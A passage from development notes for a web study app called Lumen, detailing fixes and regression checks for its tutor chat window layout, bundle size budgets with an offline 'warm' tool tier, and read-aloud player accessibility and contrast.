  It now opens Options and measures them in the sheet (both in Quiz too,
  with Answer length disabled).
- The large-text dock comment in `audit:ai-ui` said a long draft never
  undocks the Mac dock. It now says the draft never undocks it below the
  top of the tutor. The check itself, a draft with the page at the latest
  turn, is unchanged.

Regression checks, each failing before the fix and passing after:

- `audit:ai-ui` chat-fit: the long-question check types with real keys. It
  places a 10-line draft in one go, types one more key, then types six
  lines from an empty box (Shift+Enter) and leaves the box. After each step
  it needs the conversation at its end, its end uncovered and the
  conversation at or above its minimum. It runs at 1280×720, 1440×900,
  1366×768, 1225×671, 1024×768 and 1280×720 at 200% text. Against the
  rebased tip's build it failed 23 ways, at all four column sizes.
- `src/lib/tutorDock.test.mjs`: `fitQuestionBox` keeps a conversation at
  its end as the box grows, and leaves one read back where it was, both
  well above the end and just above it. Both failed on the rebased tip's
  source.
- `audit:phone-ai-ui` chat-fit: the long-question check at 320×568 with
  200% text also measures the kept question after the box loses focus and
  again at the page top. It checks the dock is back above the navigation
  at the page end, and adds a question put in the box without focus. The
  wide check runs at 1024×768, 1225×671, 1280×720, 1366×768 and 1440×900,
  loaded and on a first run. On a first run the download approval and
  Download & load must be above the dock, and the dock must not cut the
  welcome heading. Run from the rebased tip's source with its build as
  `LUMEN_URL`, it failed 3 ways: two kept or placed drafts, and 1225×671
  loaded.

New coverage for the moved selects: `audit:responsive` checks every Depth
and Answer length value in the Options sheet reads in full at each of its
viewports, including 320×568 and 360×800 at 200% text. The narrow
fine-pointer pass in `audit:controls` opens the sheet at 400 and 320 px
with 150% and 200% text and checks that neither the sheet nor the page
scrolls sideways and that both selects stay inside the sheet.

Limits, recorded:

- In a wide column with less than a line to spare (1225×671 and
  1024×768 on macOS fonts), the question box stays one line and scrolls
  inside, so the conversation keeps its minimum.
- On-device Lite still has no streaming follow (4.6 KB of route budget is
  left).

Gate on the fixed tree: `npm run check` passed (`audit:ai` 550/550, AI
eval 27 cases, hit@1 0.913). The startup entry is 715,912 bytes, the same
as the rebased tip. The route screens are 895,361 bytes: 1,047 more than
the rebased tip (894,314), 4,639 under the budget. `npm run check:browser`
passed all 13 suites on the first attempt with no retries (`audit:ai-ui`
193 s, `audit:phone-ai-ui` 59 s, `audit:controls` 144 select measurements
and 16 narrow fine-pointer screens, `audit:responsive` 478 layout and 367
control checks, `audit:a11y` 75 axe runs with the empty allowlist).

## Third review follow-up on 2026-09-29: chat window fit (#93, #94)

The branch was rebased onto main again (a79411c, the read-aloud fixes
#140); only the append-only doc rows conflicted. A second independent
re-verification found these open, reproduced against the rebased tip
(f48c5d9, built and served as `check:browser` serves a build) and fixed:

- On-device Lite on short wide windows, nothing asked yet, at the top of
  the page. 1280×609 is what a 1280×720 screen leaves Chrome. With the
  model loaded the docked question box (top 487 px) cut the welcome's
  heading (479–499 px); at 1024×640 and 1280×640 it covered the last 7 px
  of the welcome's line. On a first run it covered Download & load
  (492–536 px against the dock at 479 px, 509–553 against 510 at 1024×640).
  Measuring every tutor text and control under the dock found the same
  class on first runs at larger sizes. At 1280×720 the dock (590 px) cut
  the mode tabs (563–615 px) through their labels, and the welcome heading
  showed under its lower edge. At 1225×671 it covered the tabs too, and at
  1024×768 and 1366×768 the Grounding summary and the welcome's first
  lines. On a wide screen the page grows with the tutor, so a box docked
  before anything is asked always lies over the top of the page. Now, at
  981 px and wider, the box waits in the page flow until
  the first question, right under the welcome: the empty conversation no
  longer reserves its 360 px. The first question docks it, with the
  question above the dock. With the model loaded the box is at 565–675 px
  at every wide size, so its question line and Send (576–624 px) are on
  screen in windows 640 px tall and taller; at 1280×609 the top 33 px of
  that line are, and a short scroll shows the rest. A first run puts it
  under the welcome, below the window at 1280×720 and shorter (Send stays
  disabled until the model is loaded, and Download & load is in view).
  Phones are unchanged: #94 needs the box on screen at the first open
  there. Main kept the composer in the page flow, but 432 px tall.
- Mac tutor at 320×568 with 200% text, touch or a mouse, every theme: the
  suggested starts ran 35–308 px against the card's clipping edge at
  302 px, losing their right border and padding. The workspace's one
  column had no set width, so the Grounding toggle's unwrapped label
  (289 px of text plus padding) made it 313 px against 286 px of card. The
  conversation and the Grounding panel were both drawn past the edge; on
  main the Grounding toggle was clipped the same way. Below 1080 px the
  column is now `minmax(0, 1fr)`: the conversation is 15–301 px, the starts
  35–281 px, and the Grounding label shortens with its ellipsis. The
  branch's tighter phone welcome padding stays.
- A flaky check: `audit:phone-ai-ui` measured the Options sheet's controls
  (44 px) while the sheet was still sliding in. Paused mid-slide, at 50 ms
  and at 130 ms of the 200 ms animation, "Close request options" reads
  43.99997 px, the value that failed the gate twice under load; before 50
  ms and after the slide it reads 44 px. The sheet helpers in
  `audit:phone-ai-ui` and `audit:ai-ui` now wait for the sheet's
  animations, up to 2 s, before a check measures it. `audit:responsive`
  and `audit:controls` run with reduced motion, so their sheet has no
  animation, and `audit:a11y` already waits.
- Docs: at 1024×768 the Mac tutor's column also has no line to spare. The
  conversation is 261 px against its 260 px minimum and `--ai-field-max`
  is 48 px, so a long question or an Ask AI excerpt shows one line that
  scrolls, as at 1225×671. The limit above and the app guide now say so.

Assertions changed on purpose:

- `audit:phone-ai-ui` first open at 1280×720 required the question box to
  be docked and in view. At 981 px and wider it now requires the box in
  the page flow right under the welcome, covering nothing, and on screen
  with Send and Options at the page end. That is where Options opens,
  one tap, as before. Phones keep the docked, in-view checks.

Regression checks, each failing before the fix and passing after:

- `audit:phone-ai-ui` chat-fit: the wide check also runs at 1280×609,
  1024×640 and 1280×640, loaded and on a first run, next to 1024×768,
  1225×671, 1280×720, 1366×768 and 1440×900. At the top of the page no
  text or control of the tutor may be under the question box, and with
  nothing asked the box must be in the page flow right under the welcome
  (the conversation's end within 24 px) and on screen at the page end.
  Run from the rebased tip's source with its build as `LUMEN_URL`, it
  failed 34 ways. Text or controls were under the box in 11 states: the
  first open at 1280×720 in the app; first runs at 1024×768, 1225×671,
  1280×720 and 1366×768; and both states at 1280×609, 1024×640 and
  1280×640. At those three short sizes the older assertions failed too
  (the welcome with the model loaded, Download & load on a first run).
  The box was docked, not in the page flow, in all 17 states. Two checks
  keep the dock in use: the first question at 1280×609 and 1440×900 docks
  the box, with the question and then the answer's end above it, and a
  conversation from earlier in the session opens docked at 1280×609. Both
  pass on both trees.
- `audit:ai-ui` chat-fit: at 320×568 with 200% and 150% text and 400×800
  with 200%, with touch and with a mouse (the page's pointer is checked),
  in Paper, Night and Contrast, nothing in the tutor's card may be drawn
  past its edge, and the page must not scroll sideways. What a scroller,
  a clipping box or visually hidden text holds is left out. Against the
  rebased tip's build it failed at 320×568 with 200% text for both pointers
  in all three themes: the Grounding panel and the conversation were at
  15–328 px against the card's 15–301 px.

Limit, recorded: at 320 px with 200% text each suggested start's title
shows two short lines ending in an ellipsis. The mode badge's column is
5rem, 160 px at that size, which leaves the title 52 px. Main's starts,
widened by the same overflow (43–300 px), left it about 63 px, so it was
clamped the same way there.

Kept as it was: value fit at phone large text for the Review strip was
named again. `audit:responsive` already checks `review-values`, every
option of `.review-settings-strip select`, at every viewport, including
phone-large-text (360×800 at 200%), from #92.

Gate on the fixed tree: `npm run check` passed (`audit:ai` 563/563, AI
eval 27 cases, hit@1 0.913). The startup entry is 716,616 bytes, the same
as the rebased tip. The route screens are 899,632 bytes: 213 more than
the rebased tip (899,419), 368 under the budget, which was not raised.
`npm run check:browser` passed all 13 suites on the first attempt with no
retries, at a load average of about 12–15 from other work on the machine
(`audit:ai-ui` 201 s, `audit:phone-ai-ui` 76 s, `audit:controls` 144
select measurements and 16 narrow fine-pointer screens,
`audit:responsive` 478 layout and 367 control checks, `audit:a11y` 75 axe
runs with the empty allowlist). Only docs and one source comment changed
after that run; a rebuild gives the same startup and route byte counts.

## Budget headroom and warm tools on 2026-09-29 (#95)

Reproduced on main (a79411c), measured with the new `npm run size` pointed
at that build (`LUMEN_DIST`): the startup entry script was 716,654 of
750,000 bytes (33,346 headroom) and the install-tier route screens 895,621
of 900,000 (4,379 headroom), so almost any feature would fail `npm run
check`. The largest install file was KaTeX's 259,052-byte script, which only
TeX in edited copies, uploads and tutor answers needs.

- The build now has three tiers. `offline-routes.json` (version 2) keeps the
  install list in `files` and adds `warm`: the reader's and the tutor's TeX
  renderers with KaTeX, HTML/EPUB import, backup/encrypted export/sync fold,
  the link check and library retrieval. Settings and the Notebook left the
  startup bundle for the install tier. Measured the same way, the entry is
  617,722 bytes (132,278 headroom), install is 680,539 bytes in 42 files
  (219,461 headroom, about 199 KB gzipped), and warm is 305,197 bytes in 8
  files (about 95 KB gzipped). The HTML loads 645,997 bytes of JavaScript in
  all, against 727,141 on main: the bundler now preloads `review` and `fsrs`
  (17.8 KB) as chunks of their own, and counted against 750,000 bytes that
  total still leaves 104,003. `audit:app` prints the same lines.
- `audit:app` fails on main's build with 15 findings: no version 2, no warm
  list, KaTeX and markdownMath installed instead of warmed, none of the seven
  warm modules listed, Settings and the Notebook missing from the route list,
  and no `WARM` handler in the worker. It passes now.
- `audit:chunks` gained three drills that use a real worker and their own
  servers, and stop them.
  - Warmed, then offline: after one idle with the server stopped (HTTP cache
    cleared), backup export and import (to its review), encrypted export,
    sync export, HTML and EPUB upload, the link check, a saved tutor answer
    with `$x^2$` (drawn as KaTeX), an edited lecture with TeX, and every warm
    module, library retrieval included, work. Against main's build it fails
    at once: "the worker did not warm the tools after the first idle (0 of 0
    cached)".
  - Warming blocked: with the warm files missing from the server, the worker
    reports each as failed. With the server stopped, every warm action shows
    "This tool isn't saved on this device yet. Reconnect once, and it will
    work offline." with no error screen, no reload and no recovery marker; a
    Markdown upload still imports, tutor math reads `$x^2$` in
    `.ai-tutor__math-pending`, and the edited lecture shows its TeX source.
    Main has no warm list to block, and its tools are in the startup bundle,
    so it has no such state.
  - An update: a worker for another build installs from the same files and
    waits. Activation deletes the cache that held the previous release's
    warm tools, and on an iPhone an update usually takes over at the next
    launch, which may be offline, so the waiting worker must save its own.
    With the server stopped, the update takes over and backup export still
    works. Found while building the warm tier: `main.jsx` warmed only the
    active worker, and the drill failed with "the waiting update did not save
    the warm tools in its own cache (0 of 8)". It now also warms a waiting
    update after the first idle; install is unchanged.
  - A fourth check holds the Notebook and Settings chunks for 1.5 s: route
    focus still ends on the Notebook's `h1`, and Settings on its close
    button. Against main it fails with "the Notebook was already loaded, so
    its lazy route focus was not tested"; a build without
    `LazyRouteHeading` fails with "route focus stayed on the main landmark
    after the lazy Notebook rendered".
- `audit:visual` now waits for the worker to warm, runs optional cleanup and
  asserts the warm files survive. It opens the Notebook and Settings after a
  Home-only visit with the server stopped, and again in a launch taken
  offline (a reload from the cache), and evaluates the Settings and Notebook
  modules from the cache. Against main's build it reports "the service worker
  did not warm the tools after the first idle: no warm list", "optional
  offline file cleanup removed warm tools: no warm list" and "route screens
  did not load from the offline cache: Settings: not in the route list |
  Notebook: not in the route list".
- `tutorMarkdown.test.mjs` first renders before KaTeX loads: math is escaped
  TeX source in a code span, `$a<b>c$` and a display `<img onerror>` stay
  text, and a citation beside it still renders. On main the file does not
  load (`ensureTutorMath` does not exist), and main's renderer returns
  `<span class="katex">` for `$x^2$` as soon as the module loads. The KaTeX
  tests now await `ensureTutorMath()`, and a new test compares the loaded
  output with `katex.renderToString` for inline, display, single-dollar block
  and inline display math. Ad hoc, 408 inputs (every string literal in the
  tutor, phone, untrusted and export tests plus 15 math-heavy answers)
  rendered through the block, inline and phone renderers of main and of this
  branch after `ensureTutorMath()`: 1,224 renders, 102 of them with KaTeX, and
  no output differed. `warmTools.test.mjs` covers the typed error for Chrome,
  Firefox and Safari download failures, other errors keeping their text, and
  the chunk name reaching chunk recovery.
- Found while building it and fixed: moving the link check out of the entry
  also moved marked and DOMPurify into a shared install chunk: a build
  without the pin measures 84,818 more install bytes and 134,643 bytes of
  headroom, so `App.jsx` pins the lecture renderer in the entry. The route list named a `katex.min-*.js` placeholder
  that Vite deletes after the plugin ran, so the plugin now runs `post`. With
  Settings lazy, `audit:workflow`, `audit:annotations`, `audit:ai-ui` and
  `audit:responsive` clicked Settings controls before the chunk arrived, so
  Settings and the Notebook now preload once the first render is idle and
  render without a fallback once loaded. Those audits, and the first
  settings-drawer pass of `audit:controls`, which follows a fresh page load,
  now wait for Settings' content before they use or Tab through it: a longer
  wait, not a weaker assertion. `audit:ai-ui` saw a retry sent late because
  each retrieval went through the module loader again, so a loaded tool is
  reused.

Gate: `npm run check` passed (`audit:ai` 565/565, `audit:ai-eval` 27 cases,
hit@1 0.913), with the entry at 617,722 and the install tier at 680,539
bytes (budgets 750,000 and 900,000). The full `npm run check:browser`
passed all 13 suites on the first attempt with no retries, at a load
average of about 12–13. Before that run, `audit:chunks` also passed alone
with `LUMEN_BROWSER_RETRIES=0`. Each failure quoted above was reproduced
against main's build (`LUMEN_DIST` and `LUMEN_URL`) or against a scratch
build without the named change.

## Budget headroom and warm tools: review follow-up on 2026-09-29 (#95)

A review of the branch build (e936ad4) found these problems. Each was
reproduced against that build (served with `LUMEN_URL`, its route list read
with `LUMEN_DIST`) and is fixed with a check that fails there. The new
`LUMEN_CHUNK_DRILLS=name,…` runs single `audit:chunks` drills, which is how
each failure below was read on its own.

- **A mixed upload imported nothing.** With the converters not saved yet,
  choosing a Markdown note together with an HTML page aborted the whole
  selection with the offline toast, so the note was lost too. The Markdown
  and text files now import, and each HTML or EPUB file is listed as "…was
  not imported — This tool isn't saved on this device yet…" in the summary.
  The warming-blocked drill uploads a fresh Markdown note with the HTML page;
  on e936ad4 it saw only the offline toast.
- **Leaving a vault needed the backup tools.** Leaving loaded the backup
  bundle for the baseline delete, so it failed offline before warming,
  unlike on main. `clearSyncBaseline` (one IndexedDB delete) moved to
  `syncIdentity.js` in the entry, and leaving is main's code again. The
  warming-blocked drill leaves a vault; on e936ad4 the toast read "This tool
  isn't saved on this device yet…".
- **The typed toast dropped the action's name.** The alert read only "This
  tool isn't saved…", so after "Leave this sync vault?" or Export backup a
  screen-reader user heard no action. Every toast now keeps its prefix, for
  example "Backup failed: This tool isn't saved…". The warming-blocked drill
  expects each action's own prefix; `warmTools.test.mjs` changed that
  assertion on purpose.
- **A reachable server was described as offline.** With the server up but a
  warm file missing from its build, the first Export backup spent the
  bounded reload and the second said "Reconnect once" although the device
  was connected. `loadWarmTool` now uses the probe chunk recovery ran for the
  failure, or probes itself within the cooldown, and a reachable server gets
  the error screen's stale wording: "Lumen needs fresh app files: this tool
  belongs to a different or incomplete Lumen build…". The new `warm-stale`
  drill keeps the server up without the warm files: one bounded reload
  naming `backupTools`, then that toast, with no second reload. On e936ad4
  the second press read "This tool isn't saved…". Unit tests cover offline,
  unreachable, reachable and a probe that throws.
- **A missing KaTeX file reloaded the page.** Tutor math uses a plain
  `import()`, but Vite reports its failure through `vite:preloadError`, and
  chunk recovery reloaded the page when the server answered, against the
  code comment and the handoff. It could repeat after the cooldown on a
  tutor remount or an `online` event, while the learner typed. The failed
  import's error is now marked with `exemptFromChunkRecovery`, and the
  listener recovers one task after the event, when the mark is in place; the
  mark follows the error object, so Safari's nameless message works too. The
  new `math-reload` drill opens a saved answer on a reachable server without
  the warm files and waits 4 s: on e936ad4 the page reloaded with a marker
  naming `tutorMath-D4WRs17h.js`. A unit test dispatches the event the way
  Vite does and checks that another chunk's failure still reloads.
- **KaTeX arriving dropped focus to the page.** Drawing math replaces an
  answer's markup, so a focused link or `[S#]` button inside it was removed
  and focus fell to `<body>`, for example when Wi-Fi returned after an
  offline first launch. `useTutorMathFor` keeps an answer's TeX source while
  focus is inside it and draws once focus leaves; answers without focus draw
  at once. The new `math-focus` drill holds the warm files, focuses a link in
  a saved answer, releases them, and checks that another answer drew KaTeX,
  focus stayed on the link, and the focused answer draws after focus moves
  on. On e936ad4 focus ended on BODY.
- **Pending math could mark different spans than KaTeX.** The pending
  renderer returned the true offset from `start()`, while
  marked-katex-extension returns the index into the text left after an
  unmatched `$`, so with a stray `$$` ("price $$ then $x$") the spans moved
  when KaTeX arrived. The pending `start()` now copies upstream, quirk
  included. A unit test renders ten inputs before the load and, after it,
  with KaTeX's output swapped for the pending markup: they must match. On
  e936ad4, 4 of 10 differed.
- **Library search failures said only "unavailable".** Retrieval rejects
  with the typed error, but both tutors showed a generic line. The Mac
  tutor's stage and On-device Lite's status now add the reason ("Library
  search was unavailable. This tool isn't saved on this device yet…").
  `phone_ai_ui_audit` makes the fixture's retrieval reject with the typed
  error and records the status line; on e936ad4 it read "Library search was
  unavailable. Generating locally with no web egress…".
- **A Settings chunk failure put a second h1 in the drawer.** The error
  panel now takes `headingLevel={2}` inside the Settings dialog, with the
  same size. The new `settings-error` drill fails the chunk and the probe
  and checks that the drawer's only h1 is "Settings"; on e936ad4 it found
  ["Settings", "Lumen’s server cannot be reached"].
- **The lazy Settings focus check never tested the loading state** (a test
  defect; the product was right). It held the chunk 1.5 s from its request,
  and the idle preload asked for it about 150 ms after start, so Settings
  had usually loaded before the drawer opened (a replay of the old hold: 0
  of 5 runs saw the loading state), and it read focus before the drawer's
  requestAnimationFrame focus, which failed about 1 run in 5 under load. The
  Notebook and Settings chunks are now held until each screen has opened;
  the check asserts the loading state, waits for focus on the close button,
  releases the chunk, and checks focus again. It passed 5 of 5 times at a
  load average of about 12, and on e936ad4, where the product was already
  right.

Budgets after these fixes (`npm run size`): entry 618,604 bytes (131,396
headroom), install 681,139 bytes in 42 files (218,861 headroom), warm
305,006 bytes in 8 files. The baseline delete, the stale-build wording and
the per-file upload report cost 882 entry bytes; the focus-aware math hook
lives in the tutor chunks.

Gate: `npm run check` passed (`audit:ai` 570/570, `audit:ai-eval` 27 cases,
hit@1 0.913). The full `npm run check:browser` passed all 13 suites on the
first attempt with no retries, at a load average of about 12.

## Budget headroom and warm tools: second review follow-up on 2026-09-29 (#95)

Main moved to 079ff1d (#142, the chat window fit) during the review, so the
branch no longer merged. It is rebased onto it. On main the quiz, flashcard
and study plan views had moved from `PhoneLocalAiTutor.jsx` to the lazily
loaded `PhoneTutorResults.jsx`, whose field renderer had no math hook: kept
as it was, those fields would have shown `$…$` as TeX source for good. That
renderer now gets the same `useTutorMathFor` hook, ref and memo input as
before the move. `phone_ai_ui_audit`'s retrieval drill now comes before
main's `toggleWebFallback`, and the doc rows keep both sides. Each rebased
code commit was built on its own.

- **Another tab's turn dropped focus from an answer holding its math.** With
  focus on a link in an answer that kept its TeX source, a tutor turn saved
  by another tab (a newer profile revision in IndexedDB and a
  `lumen-profile-sync-v1` signal, as the app's save path sends) made the
  Mac tutor merge its history, which rebuilds every answer's evidence
  arrays. The answer's memo recomputed with the shared renderer, which had
  already switched to KaTeX, and the new markup dropped focus to `<body>`.
  The renderers now take the state an answer was drawn with (`{ math }`),
  so a held answer renders the same TeX source until focus leaves it. The
  `math-focus` drill now sends such a turn while the answer is held and
  checks that focus and the TeX source stay; on the rebased tip before the
  fix (6641ef7) focus ended on BODY. A unit test renders with new, equal
  evidence arrays after KaTeX loaded, with each held state; on the old
  renderer it failed with `an answer held at "idle" rendered differently
  after KaTeX loaded`. On main (079ff1d) the drill stops earlier ("the
  saved answers did not show their TeX source while KaTeX was held"), since
  main has no pending math.
- **A structured answer's field lost a focused citation on the same turn.**
  The Mac tutor's inline fields (quiz, flashcard and plan text) and On-device
  Lite's built their `{ __html }` object inside the memo, so new evidence
  arrays with the same content gave a new object, and React 19 sets
  `innerHTML` again whenever that object changes. Each field now keeps one
  object per markup string, as prose answers already did. The drill then
  focuses the `[S1]` button in a saved study plan's goal (with KaTeX drawn)
  and sends another tab's turn; on a build of this branch without that
  change focus ended on BODY.
- **The Mac tutor's typed library reason had no browser check.** Only the
  helper and On-device Lite's status were checked. `audit:ai-ui` now blocks
  the library-retrieval chunk and the chunk-recovery probe on a fresh page
  that bypasses the worker (offline, before warming), sends an Explain
  question, and checks the stage "Library search is unavailable. This tool
  isn't saved on this device yet. Reconnect once, and it will work offline.
  Using the attached lesson, without the web…", one request, and no reload.
  `LUMEN_AI_UI_CASES=library-unavailable` runs only this case. On main
  (079ff1d), where retrieval is in the entry, the stages were ["Searching
  your library…", "Library passages found. Writing the answer on your Mac,
  without the web…"]; on a build of this branch without the reason in the
  Mac stage they were ["Searching your library…", "Library search is
  unavailable. Using the attached lesson, without the web…"].

Budgets after the rebase (`npm run size`), superseding the figures above:
main (079ff1d) has entry 716,616 bytes (33,384 headroom) and install
899,632 bytes in 32 files (368 headroom). The branch has entry 618,566
bytes (131,434 headroom; the HTML loads 646,841 bytes of JavaScript, main
727,103), install 685,498 bytes in 41 files (214,502 headroom, about 200 KB
gzipped) and warm 305,006 bytes in 8 files (about 95 KB gzipped).

Gate on the rebased branch with these fixes (c83c2ef): `npm run check`
passed (`audit:ai` 574/574, `audit:ai-eval` 27 cases, hit@1 0.913). The full
`npm run check:browser` passed all 13 suites on the first attempt with no
retries, at a load average of about 11–12, including main's On-device Lite
axe runs (`audit:a11y` 75 runs, empty allowlist).

## Bugs reproduced on 2026-09-29: read-aloud panel, player and themes (#97)

Against main (a79411c), built into a scratch directory and served the way
`check:browser` serves a build, with `audit:audio`'s mocked iOS speech engine
at 393×852 unless noted:

- With the Listen panel closed (Read closes it), a `synthesis-failed` error
  removed the player and said nothing. An interruption and `pagehide` left
  the player paused with the spoken sentence as its second line; the
  message lived only in the unmounted panel. The sleep timer ended
  narration with no toast. While open, the panel's `role="status"` region
  announced every spoken sentence.
- At the end of chapter 1 the player (y 690–773) covered the Next card
  (y 662–737): `elementFromPoint` at the card's centre hit `.audio-label`.
- On phones the panel's Close and bookmark Delete were 40px, sleep chips
  36px (their 40px phone rule lost to a later 36px rule), bookmark rows
  29px, speed presets 42px, and player buttons 38×38 (34×36 at 320px). Text:
  target status 9.92px, preset labels 9.92px, sleep chips 10.88px, preset
  multipliers 8.96px, the Ready badge 7.68px, the player's label 9.76px. The
  Playlist row drew the settings divider.
- Review (1.25) showed "1.3×", and the step-0.1 slider held 1.3.
- Teaching Mode opened with focus on Exit, so Space right after opening left
  Teaching Mode.
- A Mac Chrome user agent read "Voices come from iOS", "availability and
  privacy depend on iOS", "iOS has not reported any voices" and "confirm the
  iPhone is not in a restricted audio state". An iPhone was told to install a
  voice in Settings → Accessibility → Spoken Content, which Safari's Web
  Speech does not expose.
- Measured on screen: the Night and system-dark target warning was 3.28:1
  and text on the spoken block's tint 4.37:1; the player's edge was 1.49:1
  against the Night page; the panel's message box (`.inline-warning`) was
  3.59:1 in Paper, 3.81:1 in Night and 3.64:1 in Contrast.
- A bookmark played mid-reading on a lecture over 500,000 characters said the
  target was too long but left the previous reading playing.

Already fixed by #96 (3a4de31) and only covered further here: a
160-character bookmark no longer widens the panel.

The fixes:

- `useSpeech` returns `notice {id, code, message, severity}` (`background`,
  `interrupted`, `error`, `sleep-ended`). The Reader announces each notice
  once from two persistent, initially empty regions (`.narration-live`,
  polite and `role="alert"`) that no dialog hides. The player stays up on an
  error, shows the message as its second line, and Retry (beside Stop, in
  Pause's place) replays the failed sentence through a new `togglePause`
  branch. `sleep-ended` is a toast raised in App. The panel shows messages
  but is no longer a live region. A second background event adds no second
  notice, and an over-long target stops the reading it replaces.
- The player writes `--audio-bar-space` on `.reader-view`, and
  `.has-player .reader-scroll` pads by it plus 16px.
- New tokens `--narration-block-bg`, `--audio-bar-bg`, `--audio-bar-ink`,
  `--audio-bar-ink-soft` and `--audio-bar-border` in all four palettes; the
  target warning uses `--ai-warn`; `.inline-warning` uses `--danger` on an 8%
  tint of it.
- One block under `@media (max-width: 740px), (pointer: coarse)`, after every
  unconditional narration rule, sets 44px targets, 12px labels and 11px
  metadata; the player's seven controls fit one row down to 320px (44×44
  with 2px gaps, 40×44 with 1px gaps at 360px and below).
- Speeds read `formatSpeechRate` (1.25×) and the slider steps by 0.05.
- Teaching Mode has one persistent narration control, focused on open.
- `speechPlatform(navigator)` picks a `SPEECH_COPY` entry for iOS, Mac,
  Windows, Android or other.

How each is now checked:

- `audit:audio` runs 15 new cases, each in its own browser context. They
  count the live regions holding each message (outermost `aria-live`,
  `status`, `alert` and `log` regions), hit-test the Next card, measure
  controls and text (at 320px in Contrast too, whose 2px edge is the
  tightest fit), drive Teaching Mode from the keyboard, check that keyboard
  focus follows the play control (Pause to Retry and back) and returns from
  Teaching Mode's Stop to its narration control, override the user
  agent and platform through CDP (so the Mac case also runs on Linux), and
  compute on-screen contrast from computed colours in Paper, Night,
  system-dark (emulated) and Contrast. axe cannot read `color-mix()`
  colours, so the message box is only checked here. Against main, 14 of the
  15 fail:

  ```
  - synthesis-failed with the panel closed: after synthesis-failed the player disappeared
  - interrupted with the panel closed: the player does not show “Narration was interrupted.”
  - pagehide with the panel closed: the player does not show “Playback paused when Lumen left the foreground.”
  - sleep expiry with the panel closed: the sleep timer ended narration without a toast
  - the open panel while speaking: the panel's sentence display is a live region
  - the Next card with the player visible: at 393×852 the player covers the Next card's centre: {"onCard":false,"hit":"audio-label","card":[662,737],"bar":[690,773]}
  - narration control sizes on phones: at 393 px panel controls under 44px tall: Close 40px, sleep chip 36px, bookmark row 29px, bookmark Delete 40px, speed preset 42px; at 393 px panel text too small: target status 9.92px (needs 12), preset label 9.92px (needs 12), sleep chip 10.88px (needs 12), preset multiplier 8.96px (needs 11), Ready badge 7.68px (needs 11); at 393 px the Playlist row draws the settings divider (1px); at 393 px speaking player controls under 44px tall or 40px wide: 38×38, …; at 393 px the speaking player's label is 9.76px; at 393 px a failed sentence leaves no player to measure; (the same at 320 px, with 34×36 buttons, and at 320 px in Contrast)
  - the Review speed: Review showed {"output":"1.3×","slider":"1.3","preset":"1.25×"}
  - an over-long target while reading: an over-long target left the previous reading behind: {"player":false,"speaking":true}
  - Teaching Mode and Space: Teaching Mode did not open with focus on its narration control
  - Mac Chrome wording: Mac Chrome narration wording: text names iOS: “…availability and privacy depend on iOS Speed 1” | microcopy names iOS: “…Voices come from iOS” | empty names iOS: “…iOS has not reported any voices” | blocked names iOS: “…Tap Play again and confirm the iPhone is not in a restricted audio state” | …
  - iPhone wording: iPhone narration wording: empty advises installing a voice: “Refresh the list, then install a voice in Settings → Accessibility → Spoken Content → Voices if needed” | the microcopy reads “Voices come from iOS. …”
  - narration colours in every theme: Paper: the panel's message is 3.59:1 (needs 4.5:1); Night: text on the spoken block is 4.37:1 (needs 4.5:1); Night: the player's edge on the page is 1.49:1 (needs 3:1); Night: the panel's message is 3.81:1 (needs 4.5:1); Night: the target warning is 3.28:1 (needs 4.5:1); (system-dark the same as Night); Contrast: the panel's message is 3.64:1 (needs 4.5:1)
  ```

  The 160-character bookmark case (393, 320, 320 at 200% text, and 1280 px,
  with Delete inside the panel) passes on main since #96. The main flow no
  longer asserts "Voices come from iOS": that wording changed on purpose,
  and the new cases pin each platform's copy.
- `audit:a11y` gains a `STATES` pass (the mechanism #98 describes; #98 adds
  its dialog states to it): narration speaking with a body paragraph tinted,
  a failed sentence with Retry, the Listen panel over an interrupted player
  with the Selection warning showing, and Teaching Mode, in Paper, Night and
  Contrast at 393px and 1280px (81 axe runs, empty allowlist). Against main
  it reports the Night target warning at 3.28:1 on the Listen panel at both
  widths, and the failed-sentence state cannot open in any theme.
- Unit tests fail against main in 11 places: `themeContrast.test.mjs` pairs
  `--ink` on `--narration-block-bg`, `--audio-bar-ink` and
  `--audio-bar-ink-soft` on `--audio-bar-bg`, and `--audio-bar-border`
  against `--paper-2` in all four palettes ("token --narration-block-bg is not
  defined"); `speech.test.mjs` adds `speechPlatform`, the copy tables and
  `formatSpeechRate` ("speech.js has no speechPlatform").

In Linux Chrome 154 (the puppeteer Docker image, DejaVu fonts, emulated
amd64) `audit:audio`, `audit:responsive` and `audit:a11y` passed. The first
`audit:a11y` run there passed every narration state but flagged Settings in
Night at 1280px, where axe read Paper's text colours on the Night surface
mid theme transition (a screen this change does not touch); a second run
passed in full.
VoiceOver's reading of each message, Safari's real voice list, and a real
synthesis failure need a device: they are steps in
[DEVICE_TESTING.md](DEVICE_TESTING.md) and two new `#/device-evidence` rows.

Gate: `npm run check` passed (`audit:ai` 567/567, `audit:ai-eval` 27 cases,
hit@1 0.913). The startup entry is 719,977 bytes (main 716,654; the copy
table) and the route screens 897,784 bytes (main 895,621). Main has since
merged #142 (899,632 bytes); this branch on top of it measures 901,791, over
the 900,000 budget until #95 frees room. The full `npm run check:browser`
passed all 13 suites on the first attempt with no retries (`a11y` 81 axe
runs with the empty allowlist) at a load average of about 11–14.

## Review follow-up on 2026-09-29: read-aloud panel, player and themes (#97)

The branch was rebased onto main (0c69d18, the warm tier #95 and the chat
window fit #142). Only `themeContrast.test.mjs` (the runtime list now holds
#142's tutor measurements and the player's), the `audit:a11y` summary line
(#142's On-device Lite axe runs stay beside the new `STATES`) and the
append-only docs conflicted. On main the branch measures route screens at
687,671 bytes, so it is back under the 900,000 budget.

Three review lenses reported these against the branch. Each was reproduced
against the rebased branch build (1e210c6) served on a random port, unless
noted, and is fixed:

- The new Retry check raced the replay. After a live cancel, `useSpeech`
  shows Pause at once and speaks the sentence one task later, so reading
  `speechSynthesis.current` right after Pause appears could see nothing. Run
  standalone with no retry at a load average of about 26, `audit:audio`
  failed: "synthesis-failed with the panel closed: Retry did not replay the
  sentence that failed". The interruption case read the live region in the
  same window.
- The player's space was added to the lecture's own 115px end space instead
  of replacing it. In phone landscape the Next card ended under the reader
  toolbar at maximum scroll: at 667×375 `{"onCard":false,"hit":"reader-toolbar","card":[28,103],"bar":[234,296],"toolbar":113}`,
  and at 852×393 with the background message
  `{"onCard":false,"hit":"reader-toolbar","card":[79,154],"bar":[270,368],"toolbar":122}`.
- A player message had no height limit. At 320×568 with 200% text the
  background message made the player 312px tall, and the Next card went under
  the top bar: `{"onCard":false,"hit":"app-topbar","card":[-39,46],"bar":[177,489],"toolbar":129}`.
  At 568×320 with 200% text its top was at y −194, off screen
